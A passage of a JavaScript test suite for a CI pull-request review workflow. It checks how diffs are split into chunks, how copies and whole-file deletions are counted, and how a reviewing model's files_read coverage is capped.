  const { dir, origin } = originRepo("pr-review-cli-many-");
  fs.writeFileSync(path.join(origin, "README.md"), "base\n");
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  const add = (file, text) => writeAt(origin, file, text);
  // 30 cases of 5 distinct files, and two samples repeated in 30 and 21
  // cases: 201 files, 152 distinct, 49 copies.
  for (let c = 0; c < 30; c++) {
    for (const name of [
      "case.yaml",
      "prompt.md",
      "scaffold.sh",
      "samples/a.json",
      "samples/b.json",
    ])
      add(
        `evals/case-${String(c).padStart(2, "0")}/${name}`,
        `${name} of case ${c}\n${"x".repeat(900)}\n`,
      );
    add(
      `evals/case-${String(c).padStart(2, "0")}/samples/no-write.json`,
      '{"tool":"Write","allowed":false}\n',
    );
    if (c < 21)
      add(
        `evals/case-${String(c).padStart(2, "0")}/samples/no-edit.json`,
        '{"tool":"Edit","allowed":false}\n',
      );
  }
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  const run = (id, env) => runLegStep({ dir }, work, key, id, env).out;
  const fullDiff = run("full-diff", {
    GH_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    MERGE_BASE: base,
    HEAD_SHA: head,
    DIFF_FILE: step(key, "full-diff").env.DIFF_FILE,
    FILE_LIST: step(key, "full-diff").env.FILE_LIST,
    HOLD_PATHS: "",
  });
  assert.equal(fullDiff.files, "201");
  assert.equal(fullDiff.copies, "49");
  assert.ok(
    Number(fullDiff.bytes) < 300000,
    "under the read budget: only the file count splits it",
  );
  // A stand-in for split-diff.py that honors max-bytes, max-chunks and the
  // seventh argument, max-files, as the real one does.
  const source = standInSplitter(dir);
  const s = step(key, "split");
  const cut = run("split", {
    SOURCE: source,
    SCOPE_DIFF: ".claude-lane/pr.diff",
    SCOPE_BYTES: fullDiff.bytes,
    CHUNK_DIR: s.env.CHUNK_DIR,
    READ_BUDGET: workflow.env.READ_BUDGET,
    MAX_CHUNKS: workflow.env.MAX_CHUNKS,
    CHUNK_SUMMARY_CHARS: workflow.env.CHUNK_SUMMARY_CHARS,
    CHUNK_SUMMARY_TOTAL: workflow.env.CHUNK_SUMMARY_TOTAL,
    CHUNK_COMMENTS_TOTAL: workflow.env.CHUNK_COMMENTS_TOTAL,
    CHUNK_COMMENTS: workflow.env.CHUNK_COMMENTS,
    MAX_CHUNK_FILES: workflow.env.MAX_CHUNK_FILES,
    SCOPE: "whole",
    COPIES: fullDiff.copies,
  });
  // 152 distinct files at 40 a chunk; with the copies in, 201 files would
  // need 6 chunks, more than the leg has.
  assert.equal(cut.chunks, "4");
  assert.equal(cut.files, "40,40,40,32");
  assert.equal(cut.excluded, "49");
  const groups = fs
    .readFileSync(path.join(work, ".claude-lane/identical.txt"), "utf8")
    .trim()
    .split("\n")
    .map((line) => line.split("\t"));
  const copies = groups.flatMap((group) => group.slice(1));
  assert.equal(copies.length, 49);
  const chunked = [1, 2, 3, 4].flatMap((k) =>
    [
      ...fs
        .readFileSync(
          path.join(work, s.env.CHUNK_DIR, `chunk-${k}.patch`),
          "utf8",
        )
        .matchAll(/^diff --git a\/(\S+) b\//gmu),
    ].map((m) => m[1]),
  );
  assert.equal(chunked.length, 152);
  assert.ok(
    copies.every((copy) => !chunked.includes(copy)),
    "no copy is in a chunk",
  );
  // Each group's first path stays in the read set: exactly one chunk holds it.
  for (const [first] of groups)
    assert.equal(chunked.filter((p) => p === first).length, 1, first);
  // Every chunk's prompt names the copies it left out.
  const outputs = await composeOutputs({
    COPIES: fullDiff.copies,
    EXCLUDED: cut.excluded,
    SCOPE: "whole",
    CHUNKS: cut.chunks,
    CHUNK_FILES: cut.files,
  });
  assert.equal(outputs.chunks, "4");
  assert.match(
    fs.readFileSync(promptFile(outputs, 4), "utf8"),
    /^IDENTICAL FILES: /mu,
  );
  // Each chunk read whole: complete. One file short: partial.
  const review = (n) => ({
    findings: 0,
    files_read: n,
    summary: "S",
    comments: [],
  });
  const coverage = async (reads) =>
    JSON.parse(
      (
        await extractChunks(reads.map(review), {
          CHUNK_FILES: cut.files,
          CHUNK_DIR: path.join(work, s.env.CHUNK_DIR),
          WHOLE_FILES: fullDiff.files,
          SCOPE_BYTES: fullDiff.bytes,
          COPIES: fullDiff.copies,
          EXCLUDED: cut.excluded,
        })
      ).review,
    ).coverage;
  assert.deepEqual(await coverage([40, 40, 40, 32]), {
    read: 201,
    changed: 201,
  });
  assert.deepEqual(await coverage([40, 40, 40, 31]), {
    read: 200,
    changed: 201,
  });
});

// The post-merge review of ci-workflows#958: a fixture that sorts first and
// an identical workflow added beside it, in a diff over the file cap. The
// workflow must be reviewed at its own path, never credited as a copy of the
// fixture. A type change rides along: two sections of one file.
test("an added workflow identical to a fixture is reviewed in a chunk, not credited as a copy, in every leg", async () => {
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-sensitive-");
  const add = (file, text) => writeAt(origin, file, text);
  add("README.md", "base\n");
  add("link", "a regular file\n");
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  const workflowText = "on: push\njobs: {}\n";
  add("-fixtures/ci.yml", workflowText);
  add(".github/workflows/zz-ci.yml", workflowText);
  add("docs/a.md", "same\n");
  add("docs/b.md", "same\n");
  for (let i = 0; i <= 40; i++)
    add(`f${String(i).padStart(2, "0")}.js`, `export const n = ${i};\n`);
  fs.rmSync(path.join(origin, "link"));
  fs.symlinkSync("README.md", path.join(origin, "link"));
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  const run = (id, env) => runLegStep({ dir }, work, job, id, env).out;
  const fullDiff = run("full-diff", {
    GH_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    MERGE_BASE: base,
    HEAD_SHA: head,
    DIFF_FILE: step(job, "full-diff").env.DIFF_FILE,
    FILE_LIST: step(job, "full-diff").env.FILE_LIST,
    HOLD_PATHS: "",
  });
  assert.equal(fullDiff.files, "46", job.name);
  // Only docs/b.md is a copy.
  assert.equal(fullDiff.copies, "1", job.name);
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/identical.txt"), "utf8"),
    "docs/a.md\tdocs/b.md\n",
  );
  // The many-files test's stand-in for split-diff.py, which honors the cap.
  const source = standInSplitter(dir);
  const s = step(job, "split");
  const cut = run("split", {
    SOURCE: source,
    SCOPE_DIFF: ".claude-lane/pr.diff",
    SCOPE_BYTES: fullDiff.bytes,
    CHUNK_DIR: s.env.CHUNK_DIR,
    READ_BUDGET: workflow.env.READ_BUDGET,
    MAX_CHUNKS: workflow.env.MAX_CHUNKS,
    SCOPE: "whole",
    COPIES: fullDiff.copies,
  });
  // 45 files that are not copies, the type change counted once.
  assert.equal(cut.chunks, "2", job.name);
  assert.equal(cut.files, "40,5", job.name);
  assert.equal(cut.excluded, "1", job.name);
  const chunked = [1, 2].flatMap((k) =>
    [
      ...fs
        .readFileSync(
          path.join(work, s.env.CHUNK_DIR, `chunk-${k}.patch`),
          "utf8",
        )
        .matchAll(/^diff --git a\/(\S+) b\//gmu),
    ].map((m) => m[1]),
  );
  assert.ok(chunked.includes(".github/workflows/zz-ci.yml"), job.name);
  assert.ok(chunked.includes("-fixtures/ci.yml"), job.name);
  assert.ok(!chunked.includes("docs/b.md"), job.name);
  // Each chunk read whole, the copy counted: complete.
  const reviews = cut.files.split(",").map((n) => ({
    findings: 0,
    files_read: Number(n),
    summary: "S",
    comments: [],
  }));
  const outputs = await extractChunks(reviews, {
    CHUNK_FILES: cut.files,
    CHUNK_DIR: path.join(work, s.env.CHUNK_DIR),
    WHOLE_FILES: fullDiff.files,
    SCOPE_BYTES: fullDiff.bytes,
    COPIES: fullDiff.copies,
    EXCLUDED: cut.excluded,
  });
  assert.deepEqual(JSON.parse(outputs.review).coverage, {
    read: 46,
    changed: 46,
  });
});

// claude-code-plugins#12253: a review that read every file the pull request
// adds, changes or renames was partial because the 13 files it deletes whole
// were counted as changed files to read. A deletion stays in the diff for
// context but counts in no file total: not the full-diff step's, not the
// split step's per chunk, so the chunk sum still matches it. A type change
// (a deleted and a new section of one path) still counts once.
test("a whole-file deletion counts in no file total, so a review of the rest is complete, in every leg", async () => {
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-deleted-");
  for (const name of ["gone1.js", "gone2.js", "gone3.js"])
    fs.writeFileSync(path.join(origin, name), `${name}\n`);
  fs.writeFileSync(path.join(origin, "keep.js"), "base\n");
  fs.writeFileSync(path.join(origin, "link"), "a regular file\n");
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  for (const name of ["gone1.js", "gone2.js", "gone3.js"])
    fs.rmSync(path.join(origin, name));
  fs.writeFileSync(path.join(origin, "keep.js"), "head\n");
  fs.writeFileSync(path.join(origin, "new.js"), "new\n");
  fs.rmSync(path.join(origin, "link"));
  fs.symlinkSync("keep.js", path.join(origin, "link"));
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  // A list the head planted as a symlink is replaced, not written through.
  fs.mkdirSync(path.join(work, ".claude-lane"));
  fs.symlinkSync(
    path.join(dir, "outside.txt"),
    path.join(work, ".claude-lane/files.txt"),
  );
  const run = (id, env) => runLegStep({ dir }, work, job, id, env).out;
  const fullDiff = run("full-diff", {
    GH_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    MERGE_BASE: base,
    HEAD_SHA: head,
    DIFF_FILE: step(job, "full-diff").env.DIFF_FILE,
    FILE_LIST: step(job, "full-diff").env.FILE_LIST,
    HOLD_PATHS: "",
  });
  assert.equal(fs.existsSync(path.join(dir, "outside.txt")), false, job.name);
  assert.ok(
    !fs.lstatSync(path.join(work, ".claude-lane/files.txt")).isSymbolicLink(),
    job.name,
  );
  // keep.js, new.js and link; the deletions stay in the diff but on no
  // list, and the count is the list's.
  assert.equal(fullDiff.files, "3", job.name);
  assert.equal(
    fs.readFileSync(path.join(work, ".claude-lane/files.txt"), "utf8"),
    "keep.js\nlink\nnew.js\n",
    job.name,
  );
  assert.match(
    fs.readFileSync(path.join(work, ".claude-lane/pr.diff"), "utf8"),
    /^-gone2\.js$/mu,
  );
  // One review: a model that also counted the deletions it read is capped.
  const review = (n) => ({
    findings: 0,
    files_read: n,
    summary: "S",
    comments: [],
  });
  const whole = await extract(
    { structured: JSON.stringify(review(6)) },
    { WHOLE_FILES: fullDiff.files },
  );
  assert.deepEqual(JSON.parse(whole.review).coverage, {
    read: 3,
    changed: 3,
  });
  // Two sections a chunk: a chunk of deletions alone counts 0 files.
  const source = path.join(dir, "source");
  const script = path.join(source, ".github/scripts/pr-review-main");
  fs.mkdirSync(script, { recursive: true });
  fs.writeFileSync(
    path.join(script, "split-diff.py"),
    [
      "import sys",
      "from pathlib import Path",
      "patch, out, max_bytes, max_chunks = sys.argv[1], Path(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])",
      "units = ['diff --git ' + u for u in Path(patch).read_text().split('diff --git ')[1:]]",
      "chunks = [units[i:i + 2] for i in range(0, len(units), 2)]",
      "if len(chunks) > max_chunks: sys.exit(3)",
      "for k, c in enumerate(chunks, 1): (out / f'chunk-{k}.patch').write_text(''.join(c))",
      "",
    ].join("\n"),
  );
  const s = step(job, "split");
  const cut = run("split", {
    SOURCE: source,
    SCOPE_DIFF: ".claude-lane/pr.diff",
    SCOPE_BYTES: "700000",
    CHUNK_DIR: s.env.CHUNK_DIR,
    READ_BUDGET: workflow.env.READ_BUDGET,
    MAX_CHUNKS: workflow.env.MAX_CHUNKS,
    SCOPE: "whole",
    COPIES: fullDiff.copies,
  });
  // gone1+gone2, gone3+keep.js, link's two sections, new.js.
  assert.equal(cut.chunks, "4", job.name);
  assert.equal(cut.files, "0,1,1,1", job.name);
  const outputs = await composeOutputs({
    CHUNKS: cut.chunks,
    CHUNK_FILES: cut.files,
  });
  assert.equal(outputs.chunks, "4", job.name);
  assert.equal(outputs["chunk-files"], cut.files, job.name);
  const chunked = await extractChunks(
    [review(2), review(2), review(1), review(1)],
    {
      CHUNK_FILES: cut.files,
      CHUNK_DIR: path.join(work, s.env.CHUNK_DIR),
      WHOLE_FILES: fullDiff.files,
      SCOPE_BYTES: "700000",
    },
  );
  assert.deepEqual(JSON.parse(chunked.review).coverage, {
    read: 3,
    changed: 3,
  });
});

// claude-code-plugins#12533: a pull request whose bulk was whole-file
// deletions (2.7 MB of fixtures) was partial, over the read budget, though the
// review read every file it changes. The deleted sections stay in the diff
// but not in its size, so the split step leaves it whole and the extract step
// finds it within the budget; a changed file left unread still fails.
test("a whole-file deletion counts in no diff size, so deletions alone put no review over the budget, in every leg", async () => {
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-deleted-bytes-");
  // 400000 bytes of binary fixture, more than one read budget (300000).
  fs.writeFileSync(path.join(origin, "crop.png"), Buffer.alloc(400000, 0));
  for (const name of ["case1.md", "case2.md"])
    fs.writeFileSync(path.join(origin, name), `${name}\n`.repeat(5000));
  fs.writeFileSync(path.join(origin, "keep.js"), "base\n");
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  for (const name of ["crop.png", "case1.md", "case2.md"])
    fs.rmSync(path.join(origin, name));
  fs.writeFileSync(path.join(origin, "keep.js"), "head\n");
  git(origin, "add", "-A");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  const run = (id, env) => runLegStep({ dir }, work, job, id, env).out;
  const fullDiff = run("full-diff", {
    GH_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    MERGE_BASE: base,
    HEAD_SHA: head,
    DIFF_FILE: step(job, "full-diff").env.DIFF_FILE,
    FILE_LIST: step(job, "full-diff").env.FILE_LIST,
    HOLD_PATHS: "",
  });
  const diff = path.join(work, ".claude-lane/pr.diff");
  // The deletions stay in the diff, which is over the budget.
  assert.ok(fs.statSync(diff).size > 400000, job.name);
  assert.match(fs.readFileSync(diff, "utf8"), /^-case1\.md$/mu);
  assert.equal(fullDiff.files, "1", job.name);
  // keep.js's section alone: "diff --git a/keep.js b/keep.js\n" (31),
  // "index <7>..<7> 100644\n" (30), "--- a/keep.js\n" and "+++ b/keep.js\n"
  // (14 each), "@@ -1 +1 @@\n" (12), "-base\n" and "+head\n" (6 each).
  assert.equal(fullDiff.bytes, "113", job.name);
  const s = step(job, "split");
  const cut = run("split", {
    SOURCE: path.join(dir, "no-source"),
    SCOPE_DIFF: ".claude-lane/pr.diff",
    SCOPE_BYTES: fullDiff.bytes,
    CHUNK_DIR: s.env.CHUNK_DIR,
    READ_BUDGET: workflow.env.READ_BUDGET,
    MAX_CHUNKS: workflow.env.MAX_CHUNKS,
    SCOPE: "whole",
    COPIES: fullDiff.copies,
  });
  assert.equal(cut.chunks, "1", job.name);
  const review = (n) =>
    JSON.stringify({
      findings: 0,
      files_read: n,
      summary: "S",
      comments: [],
    });
  const env = {
    WHOLE_FILES: fullDiff.files,
    SCOPE_DIFF: diff,
    SCOPE_BYTES: fullDiff.bytes,
  };
  const read = await extract({ structured: review(1) }, env);
  assert.deepEqual(JSON.parse(read.review).coverage, {
    read: 1,
    changed: 1,
  });
  const unread = await extract({ structured: review(0) }, env);
  assert.deepEqual(JSON.parse(unread.review).coverage, {
    read: 0,
    changed: 1,
  });
});

// An incremental review counts the files in scope the same way: a file the
// push deleted whole stays in the incremental diff, but not in its file list,
// files or bytes, and the split step's count of that diff agrees.
test("an incremental review leaves a file the push deleted out of its file count and size, in every leg", async () => {
  const LAST = "b".repeat(40);
  const HEAD = "a".repeat(40);
  const MB = "c".repeat(40);
  const job = key;
  const dir = makeTemporaryDirectory("pr-review-cli-incremental-deleted-");
  const prFiles = [
    { filename: "a.js", status: "modified" },
    { filename: "gone.js", status: "removed" },
  ];
  const compares = {
    [`main...${HEAD}`]: { merge_base_commit: { sha: MB } },
    [`main...${LAST}`]: { merge_base_commit: { sha: MB } },
    [`${LAST}...${HEAD}`]: {
      status: "ahead",
      files: [
        {
          filename: "a.js",
          status: "modified",
          patch: "@@ -1 +1 @@\n-x\n+y",
          changes: 2,
        },
        {
          filename: "gone.js",
          status: "removed",
          patch: "@@ -1 +0,0 @@\n-z",
          changes: 1,
        },
      ],
    },
  };
  const marker = {
    id: 41,
    user: { login: "github-actions[bot]" },
    body: [
      `<!-- claude-lane-reviewed-head lane=claude-review sha=${LAST} -->`,
      `<!-- claude-lane-reviewed-base ref=main merge-base=${MB} caller=.github/workflows/review.yml -->`,
      "**claude-review** reviewed it.",
    ].join("\n"),
  };
  const github = {
    hook: { after: () => {}, error: () => {}, wrap: () => {} },
    paginate: async (fn) => fn(),
    graphql: async (_query, { cursor }) =>
      pullRequestPage(
        { head: HEAD, changedFiles: 2, comments: [marker] },
        cursor,
      ),
    rest: {
      pulls: {
        listFiles: () => prFiles,
      },
      repos: {
        compareCommitsWithBasehead: async ({ basehead }) => {
          assert.ok(basehead in compares, basehead);
          return { data: compares[basehead] };
        },
      },
    },
  };
  const outputs = {};
  const diffFile = path.join(dir, "incremental.diff");
  const values = {
    GITHUB_WORKFLOW_REF: "o/r/.github/workflows/review.yml@refs/pull/7/merge",
    LANE: "claude-review",
    INCREMENTAL: "true",
    DOCS_ONLY_PATHS: "",
    EVENT_ACTION: "synchronize",
    PR_NUMBER: "7",
    HEAD_SHA: HEAD,
    BASE_REF: "main",
    DIFF_FILE: diffFile,
    FILE_LIST: path.join(dir, "incremental-files.txt"),
    DATA_LIST: path.join(dir, "incremental-data-files.txt"),
    GIT_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    RUNNER_TEMP: dir,
  };
  await runActionStep(step(job, "scope"), values, {
    require,
    github,
    context: { repo: { owner: "o", repo: "r" } },
    core: {
      setSecret: () => {},
      setOutput: (k, v) => {
        outputs[k] = v;
      },
      info: () => {},
      warning: (message) => assert.fail(message),
    },
  });
  assert.equal(outputs.scope, "incremental", job.name);
  assert.equal(outputs.files, "1", job.name);
  // The list the model counts against holds a.js alone, and the note names it.
  const list = path.join(dir, "incremental-files.txt");
  assert.equal(fs.readFileSync(list, "utf8"), "a.js\n", job.name);
  assert.ok(
    outputs.note.includes(`in the files listed one per line in ${list}`),
    job.name,
  );
  assert.match(fs.readFileSync(diffFile, "utf8"), /^status: removed$/mu);
  // Nor in its size: the a.js section alone, "diff --git a/a.js b/a.js\n"
  // (25) + "status: modified\n" (17) + "@@ -1 +1 @@\n" (12) + "-x\n+y\n" (6).
  assert.equal(outputs.bytes, "60", job.name);
  // The split step, one section a chunk, counts the same file.
  const work = path.join(dir, "work");
  fs.mkdirSync(path.join(work, ".claude-lane"), { recursive: true });
  fs.copyFileSync(diffFile, path.join(work, ".claude-lane/incremental.diff"));
  const script = path.join(dir, "source/.github/scripts/pr-review-main");
  fs.mkdirSync(script, { recursive: true });
  fs.writeFileSync(
    path.join(script, "split-diff.py"),
    [
      "import sys",
      "from pathlib import Path",
      "patch, out = sys.argv[1], Path(sys.argv[2])",
      "units = ['diff --git ' + u for u in Path(patch).read_text().split('diff --git ')[1:]]",
      "for k, u in enumerate(units, 1): (out / f'chunk-{k}.patch').write_text(u)",
      "",
    ].join("\n"),
  );
  const output = path.join(dir, "split.out");
  fs.writeFileSync(output, "");
  const s = step(job, "split");
  const result = spawnSync("bash", bashArgs(s), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      GITHUB_OUTPUT: output,
      ...workflow.env,
      SOURCE: path.join(dir, "source"),
      SCOPE_DIFF: ".claude-lane/incremental.diff",
      SCOPE_BYTES: "700000",
      CHUNK_DIR: s.env.CHUNK_DIR,
      READ_BUDGET: workflow.env.READ_BUDGET,
      MAX_CHUNKS: workflow.env.MAX_CHUNKS,
      SCOPE: "incremental",
      COPIES: "0",
    },
  });
  assert.equal(result.status, 0, result.stderr);
  const split = fs.readFileSync(output, "utf8");
  assert.match(split, /^chunks=2$/mu, job.name);
  assert.match(split, /^files=1,0$/mu, job.name);
});

test("the compose step writes one prompt per chunk, each with its share of the caps", async () => {
  const outputs = await composeOutputs({ CHUNKS: "3", CHUNK_FILES: "2,1,4" });
  assert.equal(outputs.chunks, "3");
  assert.equal(outputs["chunk-files"], "2,1,4");
  const prompts = [
    outputs["prompt-file"],
    promptFile(outputs, 2),
    promptFile(outputs, 3),
  ].map((file) => fs.readFileSync(file, "utf8"));
  for (const [i, prompt] of prompts.entries()) {
    assert.match(prompt, new RegExp(`CHUNK ${i + 1} OF 3:`, "u"));
    assert.match(
      prompt,
      new RegExp(`\\.claude-lane/chunks/chunk-${i + 1}\\.patch`, "u"),
    );
    assert.match(
      prompt,
      /at most 12 comments and a summary of at most 6666 characters/u,
    );
  }
  assert.match(prompts[2], /\(4 files of the scope's file list\)/u);
  assert.equal(promptFile(outputs, 4), undefined);
  const schema = JSON.parse(fs.readFileSync(outputs["schema-file"], "utf8"));
  assert.equal(schema.properties.summary.maxLength, 6666);
  assert.equal(schema.properties.comments.maxItems, 12);
  // Without a well-formed count, one review with the whole caps.
  for (const env of [
    {},
    {
      CHUNKS: String(Number(workflow.env.MAX_CHUNKS) + 1),
      CHUNK_FILES: Array(Number(workflow.env.MAX_CHUNKS) + 1)
        .fill("1")
        .join(","),
    },
    { CHUNKS: "2", CHUNK_FILES: "1" },
    { CHUNKS: "2", CHUNK_FILES: "1,01" },
  ]) {
    const one = await composeOutputs(env);
    assert.equal(one.chunks, "1", JSON.stringify(env));
    assert.equal(promptFile(one, 2), undefined);
    assert.doesNotMatch(
      fs.readFileSync(one["prompt-file"], "utf8"),
      /CHUNK 1 OF/u,
    );
    assert.equal(
      JSON.parse(fs.readFileSync(one["schema-file"], "utf8")).properties.summary
        .maxLength,
      20000,
    );
  }
});

// A chunk of 38 files beside two it deleted whole was reviewed as 36 of 38,
// and claude-code-plugins#12563's 13 files beside one deletion as 12 of 13:
// told to leave deletions out of a count the job had already left them out
// of, the model left them out twice. The prompt names the job's file list and
// has files_read count against it, with no deletion arithmetic of its own.
test("files_read counts against the scope's file list, with no deletion left for the model to subtract, in every leg", async () => {
  const job = key;
  const outputs = await composeOutputs(
    { CHUNKS: "2", CHUNK_FILES: "38,38" },
    job,
  );
  for (const file of [outputs["prompt-file"], promptFile(outputs, 2)]) {
    const prompt = fs.readFileSync(file, "utf8");
    assert.match(prompt, /\(38 files of the scope's file list\)/u, job.name);
    assert.match(
      prompt,
      /TO READ: the 38 files of the scope's file list in this chunk are the files to read\.\nCount only these in files_read, each once you read every hunk of it:\na review that read all of them returns files_read 38\. The other listed files are context, never counted\./u,
      job.name,
    );
    assert.match(
      prompt,
      /- files_read: how many files of the scope's file list you read every hunk of in the diff\n {2}file: the list REVIEW SCOPE names for an incremental review, else the FULL DIFF list\.\n {2}Count only listed files,/u,
      job.name,
    );
    assert.match(
      prompt,
      /A pure rename \(a header with no hunks\)\n {2}is read once you have seen its header\./u,
      job.name,
    );
    // A blob id matching another file's is no read (claude-code-plugins#12792).
    assert.match(
      prompt,
      /A blob id on an index line, matching another\n {2}file's or not, is not a read: read the hunks of every listed file\./u,
      job.name,
    );
    assert.doesNotMatch(prompt, /deletes whole/u, job.name);
  }
  assert.match(
    stepSource(step(job, "full-diff")),
    /Its \$files changed files are listed one per line in \$FILE_LIST; a file it deletes whole is in the diff but on no list\./u,
    job.name,
  );
});

test("every model leg runs chunk k only after chunk k-1 succeeded and handed nothing on", () => {
  for (const job of [key, subscription, fallback]) {
    // Chunks 2..N run in one loop step after the first chunk's step; the
    // loop itself runs chunk k only after chunk k-1 (run-review-chunks).
    const model = step(job, "chunks");
    assert.equal(model.uses, "$/.github/actions/run-review-chunks");
    assert.equal(
      model.with["prompt-dir"],
      `\${{ steps.compose.outputs.prompt-dir }}`,
    );
    assert.equal(model.with["chunk-first"], "2");
    assert.equal(
      model.with["chunk-last"],
      `\${{ steps.compose.outputs.chunks }}`,
    );
    assert.equal(step(job, "time-chunks").if, model.if, job.name);
    const runs = (chunks, outcome, handoff = "false") =>
      Boolean(
        evaluate(model.if, {
          steps: {
            credential: { outputs: { present: "true" } },
            compose: { outputs: { chunks } },
            claude: { outcome, outputs: { handoff } },
          },
        }),
      );
    for (const n of ["2", "4", "20"])
      assert.equal(runs(n, "success"), true, `${job.name} ${n} chunks`);
    assert.equal(runs("1", "success"), false);
    assert.equal(runs("", "success"), false);
    assert.equal(runs("2", "failure"), false);
    assert.equal(runs("2", "skipped"), false);
    assert.equal(runs("2", "success", "true"), false);
    // No extract, so no verdict, while any chunk handed off.
    const extracts = (handoffs) =>
      Boolean(
        evaluate(step(job, "extract").if, {
          steps: {
            compose: { outcome: "success" },
            credential: { outputs: { present: "true" } },
            claude: { outputs: { handoff: handoffs[0] } },
            chunks: { outputs: { handoff: handoffs[1] } },
          },
        }),
      );
    assert.equal(extracts(["false", "false"]), true);
    assert.equal(extracts(["false", ""]), true);
    assert.equal(extracts(["false", "true"]), false);
    assert.equal(extracts(["true", ""]), false);
    // The leg's outcome is the loop's when it ran, its limit the compose
    // step's loop-minutes.
    const report = step(job, "review-outcome").with;
    const ran = {
      claude: { outcome: "success", outputs: { "log-file": "l1" } },
      chunks: {
        outcome: "failure",
        outputs: { "log-file": "l2", "lane-class": "timeout" },
      },
      "time-chunks": { outputs: { "started-at": "200" } },
      compose: { outputs: { "started-at": "100", "loop-minutes": "45" } },
    };
    assert.equal(evaluate(report.outcome, { steps: ran }), "failure");
    assert.equal(evaluate(report["log-file"], { steps: ran }), "l2");
    assert.equal(evaluate(report["step-started-at"], { steps: ran }), "200");
    assert.equal(
      evaluate(report["step-timeout-minutes"], {
        steps: ran,
        inputs: { lane: "code" },
      }),
      "45",
    );
    // One chunk: the first review step's outcome and limit, as before.
    const one = {
      claude: { outcome: "failure", outputs: { "log-file": "l1" } },
      chunks: { outcome: "skipped", outputs: {} },
      compose: { outputs: { "started-at": "100" } },
    };
    assert.equal(evaluate(report.outcome, { steps: one }), "failure");
    assert.equal(evaluate(report["log-file"], { steps: one }), "l1");
    assert.equal(evaluate(report["step-started-at"], { steps: one }), "100");
    for (const [lane, limit] of [
      ["code", 14],
      ["security", 16],
    ])
      assert.equal(
        Number(
          evaluate(report["step-timeout-minutes"], {
            steps: one,
            inputs: { lane },
          }),
        ),
        limit,
      );
    assert.equal(
      evaluate(job.outputs["failure-class"], { steps: ran }),
      "timeout",
    );
  }
});

// The extract step with one review file per chunk, each chunk's diff file
// written as the split step would.
async function extractChunks(reviews, env = {}, sizes = reviews.map(() => 10)) {
  const dir = makeTemporaryDirectory("pr-review-cli-chunks-");
  fs.mkdirSync(path.join(dir, "chunks"));
  sizes.forEach((size, i) => {
    if (size !== null)
      fs.writeFileSync(
        path.join(dir, "chunks", `chunk-${i + 1}.patch`),
        "+".repeat(size),
      );
  });
  const files = {};
  const chunkEnv = {};
  reviews.forEach((review, i) => {
    const suffix = i === 0 ? "" : `_${i + 1}`;
    if (review !== null) files[`structured${suffix}`] = JSON.stringify(review);
    files[`log${suffix}`] = `${LOG}\n`;
  });
  // The first review step's outcome, then the chunk loop's chunk-outcomes.
  const outcomes = reviews.map(() => "success");
  // The chunk loop's results directory: chunk-<k>/ for every later chunk.
  const results = makeTemporaryDirectory("pr-review-cli-chunk-files-");
  chunkEnv.RESULTS_DIR = results;
  const values = {
    CHUNKS: String(reviews.length),
    CHUNK_FILES: reviews.map(() => "2").join(","),
    CHUNK_DIR: path.join(dir, "chunks"),
    CHUNK_OUTCOMES: outcomes.join(","),
    WHOLE_FILES: String(2 * reviews.length),
    SCOPE_BYTES: "700000",
    ...env,
  };
  for (const [name, content] of Object.entries(files)) {
    if (!name.includes("_")) continue;
    const [kind, k] = name.split("_");
    fs.mkdirSync(path.join(results, `chunk-${k}`), { recursive: true });
    fs.writeFileSync(
      path.join(
        results,
        `chunk-${k}`,
        kind === "structured" ? "structured.json" : "log.jsonl",
      ),
      content,
    );
  }
  return extract(
    { structured: files.structured, log: files.log },
    { ...chunkEnv, ...values },
  );
}

test("a chunked review sums every chunk's findings, comments and files read, and is never over budget", async () => {
  const chunk = (n, extra = {}) => ({
    findings: n,
    files_read: 2,
    // Distinct findings: the merge drops a comment another chunk repeats.
    comments: Array.from({ length: n }, (_, i) => ({
      ...COMMENT,
      line: 10 * n + i + 1,
      body: `Finding ${n}.${i}`,
    })),
    summary: `S${n}`,
    ...extra,
  });
  const outputs = await extractChunks([
    chunk(1),
    chunk(0, { hold: { criteria: ["cost"], reason: "Bills." } }),
    chunk(2, { files_read: 9 }),
  ]);
  assert.equal(outputs.verdict, "complete");
  const review = JSON.parse(outputs.review);
  assert.equal(review.findings, 3);
  assert.equal(review.comments.length, 3);
  // A chunk's overclaim is capped at the files the job counted in it.
  assert.deepEqual(review.coverage, { read: 6, changed: 6 });
  assert.match(
    review.summary,
    /^#### Chunk 1 of 3 \(2 files\)\n\nS1\n\n#### Chunk 2 of 3/u,
  );
  assert.deepEqual(review.hold, {
    criteria: ["cost"],
    reason: "Chunk 2: Bills.",
  });
  assert.equal(outputs.turns, "36");
  assert.equal(outputs.cost, "1.5");
  // Fewer files read than changed is partial coverage, which publish fails.
  const short = await extractChunks([chunk(0), chunk(0, { files_read: 1 })]);
